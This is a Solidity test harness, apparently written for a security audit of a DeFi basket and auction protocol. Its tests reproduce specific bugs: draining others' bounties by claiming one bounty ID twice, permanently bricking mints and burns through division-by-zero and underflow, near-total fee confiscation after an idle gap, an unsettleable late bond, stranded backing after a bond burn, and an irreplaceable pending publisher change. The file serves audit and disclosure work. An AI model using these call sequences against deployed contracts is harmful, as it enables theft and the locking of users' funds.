pragma solidity =0.8.7;

// Reviewer C (state over time). Plain 0.8.7 harness: forge-std needs >=0.8.13, the code is pinned to =0.8.7,
// so a minimal cheatcode interface is used. A test passes while the bug exists.

import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "contracts/Auction.sol";
import "contracts/Basket.sol";
import "contracts/Factory.sol";
import "contracts/test/TestToken.sol";

interface Vm {
    function roll(uint256) external;
    function warp(uint256) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
}

contract ReviewCTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant BASE = 1e18;
    uint256 constant TIMELOCK = 4 * 60 * 24; // blocks
    uint256 constant ONE_DAY_BLOCKS = 4 * 60 * 24;

    Factory factory;
    TestToken tA;
    TestToken tB;
    Basket basket;
    Auction auction;

    address publisher = address(0xB0B);
    address creator = address(0xC0FFEE);
    address bonder = address(0xB04D);
    address alice = address(0xA11CE);
    address bob = address(0xB0B0);

    function _deploy(uint256 licenseFee) internal {
        vm.roll(100);
        vm.warp(1_000_000);
        Auction aImpl = new Auction();
        Basket bImpl = new Basket();
        factory = new Factory(IAuction(address(aImpl)), IBasket(address(bImpl)));
        tA = new TestToken("A", "A");
        tB = new TestToken("B", "B");

        address[] memory toks = new address[](2);
        toks[0] = address(tA);
        toks[1] = address(tB);
        uint256[] memory w = new uint256[](2);
        w[0] = BASE;
        w[1] = BASE;

        vm.prank(publisher);
        uint256 id = factory.proposeBasketLicense(licenseFee, "Bk", "BK", toks, w);

        _fund(creator, 100 * BASE);
        vm.startPrank(creator);
        tA.approve(address(factory), type(uint256).max);
        tB.approve(address(factory), type(uint256).max);
        basket = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
        auction = Auction(address(basket.auction()));
    }

    function _fund(address who, uint256 amt) internal {
        vm.startPrank(who);
        tA.mint(amt);
        tB.mint(amt);
        vm.stopPrank();
    }

    function _mintBasket(address who, uint256 amt) internal {
        _fund(who, amt * 2);
        vm.startPrank(who);
        tA.approve(address(basket), type(uint256).max);
        tB.approve(address(basket), type(uint256).max);
        basket.mint(amt);
        IERC20(address(basket)).approve(address(auction), type(uint256).max);
        vm.stopPrank();
    }

    function _startAuctionSameWeights() internal {
        address[] memory toks = new address[](2);
        toks[0] = address(tA);
        toks[1] = address(tB);
        uint256[] memory w = new uint256[](2);
        w[0] = BASE;
        w[1] = BASE;
        vm.prank(publisher);
        basket.publishNewIndex(toks, w);
        vm.roll(block.number + TIMELOCK);
        vm.prank(publisher);
        basket.publishNewIndex(toks, w);
        require(auction.auctionOngoing(), "auction not started");
    }

    // ---------------------------------------------------------------- C-01
    // withdrawBounty marks a memory copy inactive: a bounty id can be claimed again and again,
    // so the settler drains other people's bounties (and the bounty stays claimable in later auctions).
    function test_C01_bountyClaimedTwice() public {
        _deploy(1e15);
        _mintBasket(bonder, 10 * BASE);

        _fund(alice, 100 * BASE);
        _fund(bob, 100 * BASE);
        vm.startPrank(alice);
        tA.approve(address(auction), type(uint256).max);
        uint256 idAlice = auction.addBounty(IERC20(address(tA)), 100 * BASE);
        vm.stopPrank();
        vm.startPrank(bob);
        tA.approve(address(auction), type(uint256).max);
        auction.addBounty(IERC20(address(tA)), 100 * BASE);
        vm.stopPrank();

        _startAuctionSameWeights();
        vm.roll(auction.auctionStart() + 10000); // newRatio == ibRatio(1e18) when timestamp unchanged
        vm.prank(bonder);
        auction.bondForRebalance();

        uint256[] memory ids = new uint256[](2);
        ids[0] = idAlice;
        ids[1] = idAlice; // same bounty twice
        uint256 before = tA.balanceOf(bonder);
        vm.prank(bonder);
        auction.settleAuction(ids, new address[](0), new uint256[](0), new address[](0), new uint256[](0));

        require(tA.balanceOf(bonder) - before == 200 * BASE, "bonder got 2x the bounty");
        require(tA.balanceOf(address(auction)) == 0, "bob's bounty drained");
    }

    // ---------------------------------------------------------------- C-02
    // Once totalSupply reaches 0, handleFees divides by totalSupply() == 0: every later mint reverts forever.
    function test_C02_zeroSupplyBricksBasket() public {
        _deploy(1e15);
        vm.prank(creator);
        basket.burn(BASE);
        require(basket.totalSupply() == 0, "supply 0");

        _fund(alice, 10 * BASE);
        vm.startPrank(alice);
        tA.approve(address(basket), type(uint256).max);
        tB.approve(address(basket), type(uint256).max);
        (bool ok, bytes memory ret) = address(basket).call(abi.encodeWithSelector(Basket.mint.selector, BASE));
        vm.stopPrank();
        require(!ok, "mint should revert");
        // Panic(0x12) division by zero
        require(ret.length == 36 && uint256(bytes32(_slice32(ret, 4))) == 0x12, "div-by-zero panic");

        // still bricked much later
        vm.warp(block.timestamp + 365 days);
        vm.prank(alice);
        (ok, ) = address(basket).call(abi.encodeWithSelector(Basket.mint.selector, BASE));
        require(!ok, "still bricked");
    }

    // ---------------------------------------------------------------- C-03
    // feePct = timeDiff * licenseFee / ONE_YEAR; once it reaches BASE, (BASE - feePct) underflows.
    // lastFee only advances inside handleFees, so after one long idle gap every mint/burn reverts forever:
    // holders can never redeem the underlying.
    function test_C03_idleGapLocksFundsForever() public {
        _deploy(1e17); // 10% per year
        _mintBasket(alice, 10 * BASE);

        vm.warp(block.timestamp + 3653 days); // >= ONE_YEAR * BASE / licenseFee (10 * 365.25 days)
        vm.prank(alice);
        (bool ok, bytes memory ret) = address(basket).call(abi.encodeWithSelector(Basket.burn.selector, BASE));
        require(!ok, "burn should revert");
        require(ret.length == 36 && uint256(bytes32(_slice32(ret, 4))) == 0x11, "underflow panic");

        vm.warp(block.timestamp + 1000 days);
        vm.prank(alice);
        (ok, ) = address(basket).call(abi.encodeWithSelector(Basket.burn.selector, BASE));
        require(!ok, "permanently locked");
        require(tA.balanceOf(address(basket)) == 11 * BASE, "underlying stuck in basket");
    }

    // Same root cause just before the cliff: the linear feePct approaches BASE and the fee mint explodes
    // (fee = S * feePct / (BASE - feePct)); a 10%/yr basket idle ~10 years hands ~99.99% to the fee recipients.
    function test_C03b_idleGapNearCliffConfiscates() public {
        _deploy(1e17);
        _mintBasket(alice, 10 * BASE);
        vm.warp(block.timestamp + 3652 days);
        uint256 before = tA.balanceOf(alice);
        vm.prank(alice);
        basket.burn(10 * BASE);
        uint256 got = tA.balanceOf(alice) - before;
        require(got < (10 * BASE) / 1000, "alice gets <0.1% of her backing");
        require(basket.balanceOf(publisher) > 1000 * BASE, "publisher minted >1000x supply");
    }

    // ---------------------------------------------------------------- C-04
    // After 2*ibRatio*auctionDecrement/BASE blocks (20000), a - b underflows: bondForRebalance still accepts a bond,
    // but settleAuction can never succeed. Holders cannot burn while the auction runs; the only exit is a
    // bond that is then burned.
    function test_C04_lateBondCannotSettle() public {
        _deploy(1e15);
        _mintBasket(bonder, 10 * BASE);
        _mintBasket(alice, 10 * BASE);
        _startAuctionSameWeights();

        vm.roll(auction.auctionStart() + 20001);
        // holders locked while the auction is open
        vm.prank(alice);
        (bool ok, ) = address(basket).call(abi.encodeWithSelector(Basket.burn.selector, BASE));
        require(!ok, "burn blocked during auction");

        uint256 balBefore = IERC20(address(basket)).balanceOf(bonder);
        vm.prank(bonder);
        auction.bondForRebalance(); // accepted
        uint256 bond = auction.bondAmount();
        require(bond > 0, "bond taken");

        vm.prank(bonder);
        bytes memory ret;
        (ok, ret) = address(auction).call(
            abi.encodeWithSelector(
                Auction.settleAuction.selector,
                new uint256[](0), new address[](0), new uint256[](0), new address[](0), new uint256[](0)
            )
        );
        require(!ok, "settle must revert");
        require(ret.length == 36 && uint256(bytes32(_slice32(ret, 4))) == 0x11, "underflow panic");

        vm.roll(block.number + ONE_DAY_BLOCKS);
        auction.bondBurn();
        require(IERC20(address(basket)).balanceOf(bonder) == balBefore - bond, "bonder lost bond");
    }

    // ---------------------------------------------------------------- C-05
    // auctionBurn burns the bond but leaves ibRatio unchanged: the bond's backing is owed to nobody.
    // After every holder exits, the underlying remains in the basket with totalSupply == 0 and no way out.
    function test_C05_bondBurnBackingStranded() public {
        _deploy(1e15);
        _mintBasket(bonder, BASE);
        _startAuctionSameWeights();
        vm.roll(auction.auctionStart() + 10);
        vm.prank(bonder);
        auction.bondForRebalance();
        uint256 bond = auction.bondAmount();
        uint256 ibBefore = basket.ibRatio();
        vm.roll(block.number + ONE_DAY_BLOCKS);
        auction.bondBurn();
        require(basket.ibRatio() == ibBefore, "ibRatio not raised by burned bond");

        // every holder exits
        uint256 cBal = IERC20(address(basket)).balanceOf(creator);
        vm.prank(creator);
        basket.burn(cBal);
        uint256 rest = IERC20(address(basket)).balanceOf(bonder);
        vm.prank(bonder);
        basket.burn(rest);
        require(basket.totalSupply() == 0, "no holders left");
        require(tA.balanceOf(address(basket)) == bond, "bond backing stranded (A)");
        require(tB.balanceOf(address(basket)) == bond, "bond backing stranded (B)");
    }

    // ---------------------------------------------------------------- C-06
    // A queued publisher change cannot be cancelled or replaced: after queueing X, every other address reverts
    // forever, so the publisher must hand the role to X or never change it again.
    function test_C06_pendingPublisherNotReplaceable() public {
        _deploy(1e15);
        address wrong = address(0xDEAD1);
        address right = address(0x600D);
        vm.prank(publisher);
        basket.changePublisher(wrong);

        vm.roll(block.number + TIMELOCK * 10);
        vm.prank(publisher);
        (bool ok, ) = address(basket).call(abi.encodeWithSelector(Basket.changePublisher.selector, right));
        require(!ok, "cannot replace pending publisher");

        // same for license fee: queued value cannot be replaced
        vm.prank(publisher);
        basket.changeLicenseFee(5e15);
        vm.roll(block.number + TIMELOCK * 10);
        vm.prank(publisher);
        (ok, ) = address(basket).call(abi.encodeWithSelector(Basket.changeLicenseFee.selector, 2e15));
        require(!ok, "cannot replace pending fee");
    }

    function _slice32(bytes memory b, uint256 off) internal pure returns (bytes32 r) {
        assembly {
            r := mload(add(add(b, 32), off))
        }
    }
}
